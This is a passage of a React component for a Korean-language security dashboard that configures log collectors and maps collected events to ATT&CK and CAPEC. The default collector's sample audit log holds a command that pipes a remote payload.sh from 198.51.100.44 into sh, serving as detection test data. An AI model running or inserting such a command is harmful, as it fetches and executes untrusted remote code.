import React, { useMemo, useRef, useState } from 'react';
import {
  Activity,
  AlertTriangle,
  ArrowRight,
  Calendar,
  CheckCircle2,
  Database,
  Edit3,
  FolderOpen,
  Grid,
  Loader2,
  Play,
  Plus,
  Power,
  Server,
  ShieldCheck,
  Trash2,
  Upload,
  X,
} from 'lucide-react';
import { ATTACK_TACTICS, DEVICE_CATEGORY_BY_SOURCE, MONITORED_ASSETS } from '../data/knowledgeBase';
import type {
  AnalyzedEvent,
  CollectorAgentType,
  CollectorProtocol,
  DeviceCategory,
  LogCollectionBatch,
  LogCollectorConfig,
  LogSourceType,
} from '../types/security';

interface LogCollectionViewProps {
  collectors: LogCollectorConfig[];
  batches: LogCollectionBatch[];
  events: AnalyzedEvent[];
  onUpdateCollectors: React.Dispatch<React.SetStateAction<LogCollectorConfig[]>>;
  onAddAnalyzedBatch: (newEvents: AnalyzedEvent[], batch: LogCollectionBatch) => void;
  onNavigateToNavigator: () => void;
  onNavigateToKillChain: () => void;
}

const AGENT_TYPES: CollectorAgentType[] = [
  'Fluent Bit',
  'Elastic Agent / Filebeat',
  'Vector',
  'Syslog-ng',
  'NetFlow Collector',
  'Cloud API Puller',
];

const COLLECTOR_PROTOCOLS: CollectorProtocol[] = [
  'File Tail',
  'Syslog TLS (6514)',
  'REST API Pull',
  'NetFlow UDP (2055)',
  'S3 / SQS Event',
  'WinEvent / WEC',
];

const LOG_SOURCE_TYPES: LogSourceType[] = [
  'Firewall/IPS',
  'WAF',
  'SIEM-CEF',
  'Network-Flow',
  'Linux-Audit',
  'Windows-Event',
  'K8s-Audit',
  'CloudTrail',
  'Nginx',
  'DB-Audit',
];

const DEVICE_CATEGORIES: DeviceCategory[] = [
  '단일 보안장비',
  'SIEM 장비',
  '네트워크 장비',
  '서버/클라우드',
  '데이터베이스',
];

const SCHEDULE_LABELS: Record<LogCollectorConfig['scheduleMode'], string> = {
  realtime: '실시간 스트림',
  'interval-5m': '5분 주기 수집',
  'period-pull': '기간 지정 배치',
};

function createEmptyCollector(): LogCollectorConfig {
  return {
    id: `COL-CUST-${Date.now().toString().slice(-3)}`,
    name: '신규 Linux / 애플리케이션 감사 로그 수집기',
    enabled: true,
    deviceCategory: '서버/클라우드',
    sourceType: 'Linux-Audit',
    agentType: 'Fluent Bit',
    agentHost: 'app-node-01.prod.internal',
    protocol: 'File Tail',
    sourcePath: '/var/log/audit/audit.log',
    fileFormat: 'syslog',
    targetAssetId: MONITORED_ASSETS[1].id,
    scheduleMode: 'realtime',
    samplePayload:
      '2026-12-06T23:05:10Z app-node-01 type=EXECVE msg=audit(1796599510): a0="/bin/sh" a1="-c" a2="curl -s http://198.51.100.44/payload.sh | sh" src=198.51.100.44',
    parserNoteKo: '지정된 에이전트 경로에서 이벤트를 수집하여 Sigma + Gemini로 ATT&CK/CAPEC 매핑',
  };
}

export const LogCollectionView: React.FC<LogCollectionViewProps> = ({
  collectors,
  batches,
  events,
  onUpdateCollectors,
  onAddAnalyzedBatch,
  onNavigateToNavigator,
  onNavigateToKillChain,
}) => {
  const [categoryFilter, setCategoryFilter] = useState<'all' | DeviceCategory>('all');
  const [editingCollector, setEditingCollector] = useState<LogCollectorConfig | null>(null);
  const [isCreatingNew, setIsCreatingNew] = useState(false);

  const [periodStart, setPeriodStart] = useState('2026-12-06T22:00');
  const [periodEnd, setPeriodEnd] = useState('2026-12-06T23:30');
  const [collectionMode, setCollectionMode] = useState<'period-pull' | 'realtime'>('period-pull');

  const [runningId, setRunningId] = useState<string | 'ALL' | null>(null);
  const [error, setError] = useState<string | null>(null);
  const [lastRunSummary, setLastRunSummary] = useState<{
    batchId: string;
    batchName: string;
    totalLines: number;
    activeCount: number;
    suppressedCount: number;
  } | null>(null);

  const payloadFileInputRef = useRef<HTMLInputElement | null>(null);

  const filteredCollectors = useMemo(() => {
    if (categoryFilter === 'all') return collectors;
    return collectors.filter((c) => c.deviceCategory === categoryFilter);
  }, [collectors, categoryFilter]);

  const enabledCollectors = useMemo(
    () => collectors.filter((c) => c.enabled),
    [collectors]
  );

  const agentProvenanceEvents = useMemo(() => {
    return events.slice(0, 18);
  }, [events]);

  const toggleCollectorEnabled = (id: string) => {
    onUpdateCollectors((prev) =>
      prev.map((col) => (col.id === id ? { ...col, enabled: !col.enabled } : col))
    );
  };

  const openCreateForm = () => {
    setIsCreatingNew(true);
    setEditingCollector(createEmptyCollector());
    setError(null);
  };

  const openEditForm = (collector: LogCollectorConfig) => {
    setIsCreatingNew(false);
    setEditingCollector({ ...collector });
    setError(null);
  };

  const handleSaveCollector = (e: React.FormEvent) => {
    e.preventDefault();
    if (!editingCollector) return;
    if (!editingCollector.name.trim() || !editingCollector.sourcePath.trim() || !editingCollector.agentHost.trim()) {
      setError('수집기 이름, 에이전트 호스트, 소스 경로를 모두 입력하세요.');
      return;
    }

    onUpdateCollectors((prev) => {
      if (isCreatingNew) {
        return [editingCollector, ...prev];
      }
      return prev.map((c) => (c.id === editingCollector.id ? editingCollector : c));
    });
    setEditingCollector(null);
    setIsCreatingNew(false);
    setError(null);
  };

  const handleDeleteCollector = (id: string) => {
    onUpdateCollectors((prev) => prev.filter((c) => c.id !== id));
    if (editingCollector?.id === id) {
      setEditingCollector(null);
    }
  };

  const handlePayloadFileLoad = async (file: File) => {
    if (!editingCollector) return;
    try {
      const text = await file.text();
      const ext = file.name.split('.').pop()?.toLowerCase();
      let detectedFormat: LogCollectorConfig['fileFormat'] = editingCollector.fileFormat;
      if (ext === 'json' || ext === 'ndjson') detectedFormat = 'json';
      else if (ext === 'csv') detectedFormat = 'csv';
      else if (ext === 'cef') detectedFormat = 'cef';
      else if (ext === 'log' || ext === 'txt') detectedFormat = 'syslog';

      setEditingCollector((prev) =>
        prev
          ? {
              ...prev,
              fileFormat: detectedFormat,
              samplePayload: text.slice(0, 6000),
            }
          : null
      );
      setError(null);
    } catch {
      setError('업로드한 로그 파일을 읽는 중 오류가 발생했습니다.');
    }
  };

  const runCollectionByConfigs = async (
    targetCollectors: LogCollectorConfig[],
    runKey: string | 'ALL',
    customBatchName: string
  ) => {
    const validTargets = targetCollectors.filter((c) => c.samplePayload.trim().length > 0);
    if (validTargets.length === 0) {
      setError('실행할 수집 구성이 없거나 수집 대상 로그 페이로드가 비어 있습니다.');
      return;
    }

    setRunningId(runKey);
    setError(null);

    try {
      const connectorEntries = validTargets.map((col) => ({
        connectorId: col.id,
        collectorAgent: `${col.agentType} (${col.agentHost})`,
        sourcePath: `${col.protocol} · ${col.sourcePath}`,
        sourceType: col.sourceType,
        deviceCategory: col.deviceCategory,
        targetAssetId: col.targetAssetId,
        fileFormat: col.fileFormat,
        rawLogs: col.samplePayload,
      }));

      const resp = await fetch('/api/analyze-logs', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          collectionMode,
          fileFormat: 'auto',
          periodStart: periodStart ? new Date(periodStart).toISOString() : undefined,
          periodEnd: periodEnd ? new Date(periodEnd).toISOString() : undefined,
          batchName: customBatchName,
          connectorEntries,
        }),
      });

      const data = await resp.json();
      if (!resp.ok) {
        throw new Error(data.error || '수집 설정 기반 로그 분석에 실패했습니다.');
      }

      const analyzedEvents = data.events as AnalyzedEvent[];
      const batchSummary = data.batchSummary as LogCollectionBatch;
      const nowIso = new Date().toISOString();

      const countByConnector = new Map<string, number>();
      for (const evt of analyzedEvents) {
        if (evt.connectorId) {
          countByConnector.set(evt.connectorId, (countByConnector.get(evt.connectorId) ?? 0) + 1);
        }
      }

      onUpdateCollectors((prev) =>
        prev.map((col) => {
          const matchedCount = countByConnector.get(col.id);
          if (matchedCount !== undefined) {
            return {
              ...col,
              lastCollectedAt: nowIso,
              lastCollectedCount: matchedCount,
            };
          }
          return col;
        })
      );

      onAddAnalyzedBatch(analyzedEvents, batchSummary);
      setLastRunSummary({
        batchId: batchSummary.id,
        batchName: batchSummary.name,
        totalLines: batchSummary.totalLines,
        activeCount: batchSummary.activeCount,
        suppressedCount: batchSummary.suppressedCount,
      });
    } catch (err) {
      setError((err as Error).message);
    } finally {
      setRunningId(null);
    }
  };

  return (
    <div className="space-y-6">
      {/* Header & Pipeline Execution Controls */}
      <div className="bg-white dark:bg-slate-900 border border-slate-200 dark:border-slate-800 rounded-lg p-5 space-y-4">
        <div className="flex flex-wrap items-start justify-between gap-4 pb-4 border-b border-slate-200 dark:border-slate-800">
          <div className="space-y-1">
            <h2 className="text-base font-semibold text-slate-900 dark:text-slate-100">
              로그 수집 에이전트 · 소스 경로 구성 및 정규화 파이프라인
            </h2>
            <p className="text-xs text-slate-500 dark:text-slate-400">
              어느 수집 에이전트(Fluent Bit, Vector, Elastic Agent, Syslog-ng, NetFlow)가 어느 경로·프로토콜에서 로그를 가져올지 설정하고, 해당 구성대로 수집·분석하여 ATT&amp;CK · CAPEC · CWE로 매핑합니다.
            </p>
          </div>

          <div className="flex flex-wrap items-center gap-2 shrink-0">
            <button
              type="button"
              onClick={openCreateForm}
              className="inline-flex items-center gap-1.5 px-3 py-2 text-xs font-medium rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-800 text-slate-800 dark:text-slate-100 hover:bg-slate-50 dark:hover:bg-slate-700 whitespace-nowrap"
            >
              <Plus className="w-3.5 h-3.5" />
              <span>새 수집 에이전트 등록</span>
            </button>

            <button
              type="button"
              onClick={onNavigateToKillChain}
              className="inline-flex items-center gap-1.5 px-3 py-2 text-xs font-medium rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-800 text-slate-700 dark:text-slate-200 hover:bg-slate-50 dark:hover:bg-slate-700 whitespace-nowrap"
            >
              <Activity className="w-3.5 h-3.5" />
              <span>킬체인 관제 보기</span>
            </button>

            <button
              type="button"
              onClick={onNavigateToNavigator}
              className="inline-flex items-center gap-1.5 px-3 py-2 text-xs font-medium rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-800 text-slate-700 dark:text-slate-200 hover:bg-slate-50 dark:hover:bg-slate-700 whitespace-nowrap"
            >
              <Grid className="w-3.5 h-3.5" />
              <span>ATT&amp;CK 히트맵</span>
            </button>
          </div>
        </div>

        {/* Execution Parameters Bar */}
        <div className="grid grid-cols-1 lg:grid-cols-12 gap-3 items-end">
          <div className="lg:col-span-3 space-y-1">
            <label className="flex items-center gap-1 text-[11px] font-medium text-slate-600 dark:text-slate-400">
              <Calendar className="w-3 h-3" />
              <span>수집 대상 시작 일시</span>
            </label>
            <input
              type="datetime-local"
              value={periodStart}
              onChange={(e) => setPeriodStart(e.target.value)}
              className="w-full px-2.5 py-1.5 font-mono text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
            />
          </div>

          <div className="lg:col-span-3 space-y-1">
            <label className="flex items-center gap-1 text-[11px] font-medium text-slate-600 dark:text-slate-400">
              <Calendar className="w-3 h-3" />
              <span>수집 대상 종료 일시</span>
            </label>
            <input
              type="datetime-local"
              value={periodEnd}
              onChange={(e) => setPeriodEnd(e.target.value)}
              className="w-full px-2.5 py-1.5 font-mono text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
            />
          </div>

          <div className="lg:col-span-2 space-y-1">
            <label className="block text-[11px] font-medium text-slate-600 dark:text-slate-400">
              파이프라인 실행 모드
            </label>
            <select
              value={collectionMode}
              onChange={(e) => setCollectionMode(e.target.value as 'period-pull' | 'realtime')}
              className="w-full px-2.5 py-1.5 text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
            >
              <option value="period-pull">기간 지정 Pull 수집</option>
              <option value="realtime">실시간 스트림 Pull</option>
            </select>
          </div>

          <div className="lg:col-span-4 flex flex-wrap items-center justify-end gap-3">
            <div className="text-xs text-slate-600 dark:text-slate-400 font-mono tabular-nums">
              활성 커넥터 {enabledCollectors.length} / {collectors.length}개
            </div>
            <button
              type="button"
              disabled={runningId !== null || enabledCollectors.length === 0}
              onClick={() =>
                void runCollectionByConfigs(
                  enabledCollectors,
                  'ALL',
                  `에이전트 구성 기반 일괄 수집 (${enabledCollectors.length}개 커넥터)`
                )
              }
              className="inline-flex items-center gap-1.5 px-4 py-2 text-xs font-semibold rounded-lg bg-blue-600 text-white hover:bg-blue-700 disabled:opacity-60 transition-colors whitespace-nowrap"
            >
              {runningId === 'ALL' ? (
                <Loader2 className="w-3.5 h-3.5 animate-spin" />
              ) : (
                <Play className="w-3.5 h-3.5" />
              )}
              <span>
                {runningId === 'ALL'
                  ? '수집 및 ATT&CK/CAPEC 분석 중...'
                  : '활성 수집 구성 전체 수집 및 매핑 실행'}
              </span>
            </button>
          </div>
        </div>

        {/* Category Filter Tabs */}
        <div className="flex flex-wrap items-center justify-between gap-3 pt-2">
          <div className="flex flex-wrap items-center gap-1 p-1 bg-slate-100 dark:bg-slate-800 rounded-lg border border-slate-200 dark:border-slate-700">
            <button
              type="button"
              onClick={() => setCategoryFilter('all')}
              className={`px-3 py-1 text-xs font-medium rounded-md transition-colors whitespace-nowrap ${
                categoryFilter === 'all'
                  ? 'bg-white dark:bg-slate-900 text-slate-900 dark:text-slate-100 shadow-sm'
                  : 'text-slate-600 dark:text-slate-400'
              }`}
            >
              전체 ({collectors.length})
            </button>
            {DEVICE_CATEGORIES.map((cat) => {
              const cnt = collectors.filter((c) => c.deviceCategory === cat).length;
              return (
                <button
                  key={cat}
                  type="button"
                  onClick={() => setCategoryFilter(cat)}
                  className={`px-3 py-1 text-xs font-medium rounded-md transition-colors whitespace-nowrap ${
                    categoryFilter === cat
                      ? 'bg-white dark:bg-slate-900 text-slate-900 dark:text-slate-100 shadow-sm'
                      : 'text-slate-600 dark:text-slate-400'
                  }`}
                >
                  {cat} ({cnt})
                </button>
              );
            })}
          </div>

          {lastRunSummary && (
            <div className="flex items-center gap-2 text-xs text-emerald-700 dark:text-emerald-400 font-medium">
              <CheckCircle2 className="w-4 h-4 shrink-0" />
              <span>
                [{lastRunSummary.batchName}] {lastRunSummary.totalLines}건 매핑 완료 (활성 {lastRunSummary.activeCount}건 · 억제 {lastRunSummary.suppressedCount}건)
              </span>
              <button
                type="button"
                onClick={onNavigateToNavigator}
                className="inline-flex items-center gap-1 underline hover:no-underline ml-1"
              >
                <span>히트맵 확인</span>
                <ArrowRight className="w-3 h-3" />
              </button>
            </div>
          )}
        </div>

        {error && (
          <div className="p-3 rounded-lg bg-red-50 dark:bg-red-950/40 border border-red-200 dark:border-red-800 text-xs text-red-700 dark:text-red-300 flex items-center gap-2">
            <AlertTriangle className="w-4 h-4 shrink-0" />
            <span>{error}</span>
          </div>
        )}
      </div>

      {/* Collector Configuration Form (Create / Edit) */}
      {editingCollector && (
        <form
          onSubmit={handleSaveCollector}
          className="bg-white dark:bg-slate-900 border border-blue-300 dark:border-blue-800 rounded-lg p-5 space-y-4"
        >
          <div className="flex items-center justify-between pb-3 border-b border-slate-200 dark:border-slate-800">
            <div className="flex items-center gap-2">
              <Server className="w-4 h-4 text-blue-600" />
              <h3 className="text-sm font-semibold text-slate-900 dark:text-slate-100">
                {isCreatingNew
                  ? '새 로그 수집 에이전트 및 경로 구성'
                  : `수집 에이전트 구성 편집 (${editingCollector.id})`}
              </h3>
            </div>
            <button
              type="button"
              onClick={() => {
                setEditingCollector(null);
                setIsCreatingNew(false);
              }}
              className="p-1 text-slate-400 hover:text-slate-700 dark:hover:text-slate-200"
            >
              <X className="w-4 h-4" />
            </button>
          </div>

          <div className="grid grid-cols-1 md:grid-cols-3 gap-3">
            <div className="space-y-1">
              <label className="block text-[11px] font-medium text-slate-600 dark:text-slate-400">
                커넥터 이름
              </label>
              <input
                type="text"
                value={editingCollector.name}
                onChange={(e) =>
                  setEditingCollector((p) => (p ? { ...p, name: e.target.value } : null))
                }
                className="w-full px-2.5 py-1.5 text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
              />
            </div>

            <div className="space-y-1">
              <label className="block text-[11px] font-medium text-slate-600 dark:text-slate-400">
                로그 소스 타입 (장비군 자동 연동)
              </label>
              <select
                value={editingCollector.sourceType}
                onChange={(e) => {
                  const src = e.target.value as LogSourceType;
                  setEditingCollector((p) =>
                    p
                      ? {
                          ...p,
                          sourceType: src,
                          deviceCategory: DEVICE_CATEGORY_BY_SOURCE[src],
                        }
                      : null
                  );
                }}
                className="w-full px-2.5 py-1.5 text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
              >
                {LOG_SOURCE_TYPES.map((st) => (
                  <option key={st} value={st}>
                    {DEVICE_CATEGORY_BY_SOURCE[st]} · {st}
                  </option>
                ))}
              </select>
            </div>

            <div className="space-y-1">
              <label className="block text-[11px] font-medium text-slate-600 dark:text-slate-400">
                대상 관제 자산 (위험도 가중치)
              </label>
              <select
                value={editingCollector.targetAssetId}
                onChange={(e) =>
                  setEditingCollector((p) => (p ? { ...p, targetAssetId: e.target.value } : null))
                }
                className="w-full px-2.5 py-1.5 text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
              >
                {MONITORED_ASSETS.map((a) => (
                  <option key={a.id} value={a.id}>
                    {a.name} ({a.tier} · {a.criticalityWeight}x)
                  </option>
                ))}
              </select>
            </div>
          </div>

          <div className="grid grid-cols-1 md:grid-cols-4 gap-3">
            <div className="space-y-1">
              <label className="block text-[11px] font-medium text-slate-600 dark:text-slate-400">
                수집 에이전트 유형
              </label>
              <select
                value={editingCollector.agentType}
                onChange={(e) =>
                  setEditingCollector((p) =>
                    p ? { ...p, agentType: e.target.value as CollectorAgentType } : null
                  )
                }
                className="w-full px-2.5 py-1.5 text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
              >
                {AGENT_TYPES.map((a) => (
                  <option key={a} value={a}>
                    {a}
                  </option>
                ))}
              </select>
            </div>

            <div className="space-y-1">
              <label className="block text-[11px] font-medium text-slate-600 dark:text-slate-400">
                에이전트 호스트 / DaemonSet 노드
              </label>
              <input
                type="text"
                value={editingCollector.agentHost}
                onChange={(e) =>
                  setEditingCollector((p) => (p ? { ...p, agentHost: e.target.value } : null))
                }
                placeholder="예: fluentbit-eks-prod-01"
                className="w-full px-2.5 py-1.5 font-mono text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
              />
            </div>

            <div className="space-y-1">
              <label className="block text-[11px] font-medium text-slate-600 dark:text-slate-400">
                수집 프로토콜 / 전송 방식
              </label>
              <select
                value={editingCollector.protocol}
                onChange={(e) =>
                  setEditingCollector((p) =>
                    p ? { ...p, protocol: e.target.value as CollectorProtocol } : null
                  )
                }
                className="w-full px-2.5 py-1.5 text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
              >
                {COLLECTOR_PROTOCOLS.map((prot) => (
                  <option key={prot} value={prot}>
                    {prot}
                  </option>
                ))}
              </select>
            </div>

            <div className="space-y-1">
              <label className="block text-[11px] font-medium text-slate-600 dark:text-slate-400">
                파일 포맷 &amp; 수집 스케줄
              </label>
              <div className="grid grid-cols-2 gap-1.5">
                <select
                  value={editingCollector.fileFormat}
                  onChange={(e) =>
                    setEditingCollector((p) =>
                      p
                        ? {
                            ...p,
                            fileFormat: e.target.value as LogCollectorConfig['fileFormat'],
                          }
                        : null
                    )
                  }
                  className="px-2 py-1.5 text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
                >
                  <option value="auto">자동</option>
                  <option value="syslog">Syslog</option>
                  <option value="cef">CEF</option>
                  <option value="json">JSON</option>
                  <option value="csv">CSV</option>
                </select>
                <select
                  value={editingCollector.scheduleMode}
                  onChange={(e) =>
                    setEditingCollector((p) =>
                      p
                        ? {
                            ...p,
                            scheduleMode: e.target.value as LogCollectorConfig['scheduleMode'],
                          }
                        : null
                    )
                  }
                  className="px-2 py-1.5 text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
                >
                  <option value="realtime">실시간</option>
                  <option value="interval-5m">5분 주기</option>
                  <option value="period-pull">기간 배치</option>
                </select>
              </div>
            </div>
          </div>

          <div className="grid grid-cols-1 md:grid-cols-2 gap-3">
            <div className="space-y-1">
              <label className="flex items-center gap-1 text-[11px] font-medium text-slate-600 dark:text-slate-400">
                <FolderOpen className="w-3 h-3" />
                <span>수집 경로 / URI / 이벤트 채널 (Source Path)</span>
              </label>
              <input
                type="text"
                value={editingCollector.sourcePath}
                onChange={(e) =>
                  setEditingCollector((p) => (p ? { ...p, sourcePath: e.target.value } : null))
                }
                placeholder="예: /var/log/audit/audit.log 또는 s3://bucket/prefix/*.json"
                className="w-full px-2.5 py-1.5 font-mono text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
              />
            </div>

            <div className="space-y-1">
              <label className="block text-[11px] font-medium text-slate-600 dark:text-slate-400">
                정규화 파서 · 매핑 설명
              </label>
              <input
                type="text"
                value={editingCollector.parserNoteKo}
                onChange={(e) =>
                  setEditingCollector((p) => (p ? { ...p, parserNoteKo: e.target.value } : null))
                }
                className="w-full px-2.5 py-1.5 text-xs rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-950 text-slate-900 dark:text-slate-100"
              />
            </div>
          </div>

          <div className="space-y-1.5">
            <div className="flex items-center justify-between gap-2">
              <label className="text-[11px] font-medium text-slate-600 dark:text-slate-400">
                해당 경로에서 수집할 로그 페이로드 / 샘플 파일 바인딩
              </label>
              <div className="flex items-center gap-2">
                <input
                  ref={payloadFileInputRef}
                  type="file"
                  accept=".log,.txt,.json,.ndjson,.csv,.cef"
                  className="hidden"
                  onChange={(e) => {
                    const f = e.target.files?.[0];
                    if (f) void handlePayloadFileLoad(f);
                  }}
                />
                <button
                  type="button"
                  onClick={() => payloadFileInputRef.current?.click()}
                  className="inline-flex items-center gap-1 px-2.5 py-1 text-[11px] font-medium rounded border border-slate-200 dark:border-slate-700 bg-slate-50 dark:bg-slate-800 text-slate-700 dark:text-slate-200 hover:bg-slate-100 dark:hover:bg-slate-700"
                >
                  <Upload className="w-3 h-3" />
                  <span>경로 로그 파일 불러오기</span>
                </button>
              </div>
            </div>
            <textarea
              rows={4}
              spellCheck={false}
              value={editingCollector.samplePayload}
              onChange={(e) =>
                setEditingCollector((p) => (p ? { ...p, samplePayload: e.target.value } : null))
              }
              className="w-full p-2.5 font-mono text-[11px] rounded-lg border border-slate-200 dark:border-slate-700 bg-slate-950 text-slate-100"
            />
          </div>

          <div className="flex items-center justify-end gap-2 pt-1">
            <button
              type="button"
              onClick={() => {
                setEditingCollector(null);
                setIsCreatingNew(false);
              }}
              className="px-3 py-1.5 text-xs font-medium rounded-lg border border-slate-200 dark:border-slate-700 text-slate-700 dark:text-slate-300 hover:bg-slate-50 dark:hover:bg-slate-800"
            >
              취소
            </button>
            <button
              type="submit"
              className="px-4 py-1.5 text-xs font-semibold rounded-lg bg-blue-600 text-white hover:bg-blue-700"
            >
              수집 구성 저장
            </button>
          </div>
        </form>
      )}

      {/* Collector Agents & Source Paths Table */}
      <div className="bg-white dark:bg-slate-900 border border-slate-200 dark:border-slate-800 rounded-lg overflow-hidden">
        <div className="px-4 py-3 border-b border-slate-200 dark:border-slate-800 flex flex-wrap items-center justify-between gap-2">
          <div className="flex items-center gap-2">
            <Server className="w-4 h-4 text-slate-600 dark:text-slate-300" />
            <h3 className="text-sm font-semibold text-slate-900 dark:text-slate-100">
              구성된 수집 에이전트 및 소스 경로 ({filteredCollectors.length})
            </h3>
          </div>
          <div className="text-[11px] text-slate-500 dark:text-slate-400">
            각 에이전트의 경로·프로토콜·자산 설정에 따라 로그를 수집하고 즉시 Sigma + Gemini 분석 파이프라인으로 전달합니다.
          </div>
        </div>

        <div className="overflow-x-auto">
          <table className="w-full text-left border-collapse">
            <thead>
              <tr className="bg-slate-50 dark:bg-slate-800/60 border-b border-slate-200 dark:border-slate-800 text-[11px] font-semibold text-slate-600 dark:text-slate-300">
                <th className="py-2.5 px-3 whitespace-nowrap">상태</th>
                <th className="py-2.5 px-3 whitespace-nowrap">수집기 · 장비군</th>
                <th className="py-2.5 px-3 whitespace-nowrap">에이전트 · 호스트</th>
                <th className="py-2.5 px-3 min-w-[260px]">프로토콜 · 소스 경로 (Path)</th>
                <th className="py-2.5 px-3 whitespace-nowrap">포맷 · 대상 자산</th>
                <th className="py-2.5 px-3 whitespace-nowrap">수집 주기 · 최근 실적</th>
                <th className="py-2.5 px-3 text-right whitespace-nowrap">실행 / 관리</th>
              </tr>
            </thead>
            <tbody className="divide-y divide-slate-200 dark:divide-slate-800 text-xs">
              {filteredCollectors.map((col) => {
                const asset = MONITORED_ASSETS.find((a) => a.id === col.targetAssetId);
                const isRunningThis = runningId === col.id || runningId === 'ALL';
                return (
                  <tr
                    key={col.id}
                    className={`align-top ${
                      col.enabled
                        ? 'hover:bg-slate-50 dark:hover:bg-slate-800/30'
                        : 'bg-slate-50/70 dark:bg-slate-900/40 opacity-65'
                    }`}
                  >
                    <td className="py-3 px-3 whitespace-nowrap">
                      <button
                        type="button"
                        onClick={() => toggleCollectorEnabled(col.id)}
                        className={`inline-flex items-center gap-1 px-2 py-1 text-[11px] font-medium rounded border transition-colors ${
                          col.enabled
                            ? 'bg-emerald-50 dark:bg-emerald-950/40 border-emerald-200 dark:border-emerald-800 text-emerald-700 dark:text-emerald-400'
                            : 'bg-slate-100 dark:bg-slate-800 border-slate-200 dark:border-slate-700 text-slate-600 dark:text-slate-400'
                        }`}
                      >
                        <Power className="w-3 h-3" />
                        <span>{col.enabled ? '활성' : '중지'}</span>
                      </button>
                    </td>

                    <td className="py-3 px-3">
                      <div className="font-semibold text-slate-900 dark:text-slate-100">
                        {col.name}
                      </div>
                      <div className="font-mono text-[11px] text-slate-500 dark:text-slate-400">
                        {col.id} · {col.deviceCategory} · {col.sourceType}
                      </div>
                    </td>

                    <td className="py-3 px-3 whitespace-nowrap">
                      <div className="font-medium text-slate-900 dark:text-slate-100">
                        {col.agentType}
                      </div>
                      <div className="font-mono text-[11px] text-slate-500 dark:text-slate-400">
                        {col.agentHost}
                      </div>
                    </td>

                    <td className="py-3 px-3 space-y-1">
                      <div className="text-[11px] font-medium text-blue-700 dark:text-blue-400">
                        {col.protocol}
                      </div>
                      <div
                        className="font-mono text-[11px] text-slate-800 dark:text-slate-200 bg-slate-100 dark:bg-slate-800/80 px-2 py-1 rounded break-all"
                        title={col.sourcePath}
                      >
                        {col.sourcePath}
                      </div>
                      <div className="text-[11px] text-slate-500 dark:text-slate-400">
                        {col.parserNoteKo}
                      </div>
                    </td>

                    <td className="py-3 px-3 whitespace-nowrap">
                      <div className="font-mono uppercase text-[11px] font-semibold text-slate-700 dark:text-slate-300">
                        {col.fileFormat}
                      </div>
                      <div className="text-[11px] text-slate-600 dark:text-slate-400">
                        {asset?.name ?? col.targetAssetId} ({asset?.criticalityWeight ?? 1}x)
                      </div>
                    </td>

                    <td className="py-3 px-3 whitespace-nowrap font-mono tabular-nums text-[11px]">
                      <div className="text-slate-800 dark:text-slate-200 font-sans font-medium">
                        {SCHEDULE_LABELS[col.scheduleMode]}
                      </div>
                      <div className="text-slate-500 dark:text-slate-400">
                        {col.lastCollectedAt
                          ? `${col.lastCollectedAt.slice(5, 19).replace('T', ' ')} · ${col.lastCollectedCount ?? 0}건`
                          : '미수집'}
                      </div>
                    </td>

                    <td className="py-3 px-3 text-right whitespace-nowrap">
                      <div className="inline-flex items-center gap-1.5">
                        <button
                          type="button"
                          disabled={runningId !== null}
                          onClick={() =>
                            void runCollectionByConfigs(
                              [col],
                              col.id,
                              `[${col.id}] ${col.agentType} 경로 수집`
                            )
                          }
                          className="inline-flex items-center gap-1 px-2.5 py-1 text-[11px] font-semibold rounded bg-blue-600 text-white hover:bg-blue-700 disabled:opacity-60"
                        >
                          {isRunningThis ? (
                            <Loader2 className="w-3 h-3 animate-spin" />
                          ) : (
                            <Play className="w-3 h-3" />
                          )}
                          <span>즉시 수집</span>
                        </button>
                        <button
                          type="button"
                          onClick={() => openEditForm(col)}
                          className="p-1.5 rounded border border-slate-200 dark:border-slate-700 text-slate-600 dark:text-slate-300 hover:bg-slate-100 dark:hover:bg-slate-800"
                          title="에이전트·경로 설정 편집"
                        >
                          <Edit3 className="w-3.5 h-3.5" />
                        </button>
                        {col.id.startsWith('COL-CUST-') && (
                          <button
                            type="button"
                            onClick={() => handleDeleteCollector(col.id)}
                            className="p-1.5 rounded border border-slate-200 dark:border-slate-700 text-red-600 dark:text-red-400 hover:bg-red-50 dark:hover:bg-red-950/40"
                            title="커스텀 수집기 삭제"
                          >
                            <Trash2 className="w-3.5 h-3.5" />
                          </button>
                        )}
                      </div>
                    </td>
                  </tr>
                );
              })}
            </tbody>
          </table>
        </div>
      </div>

      {/* Mapped Pipeline Output & Batch History */}
      <div className="grid grid-cols-1 xl:grid-cols-12 gap-4 items-start">
        {/* Mapped Events with Agent & Path Provenance */}
        <div className="xl:col-span-8 bg-white dark:bg-slate-900 border border-slate-200 dark:border-slate-800 rounded-lg overflow-hidden">
          <div className="px-4 py-3 border-b border-slate-200 dark:border-slate-800 flex flex-wrap items-center justify-between gap-2">
            <div>
              <h3 className="text-sm font-semibold text-slate-900 dark:text-slate-100">
                수집·가공 및 ATT&amp;CK · CAPEC · CWE 매핑 결과 ({agentProvenanceEvents.length})
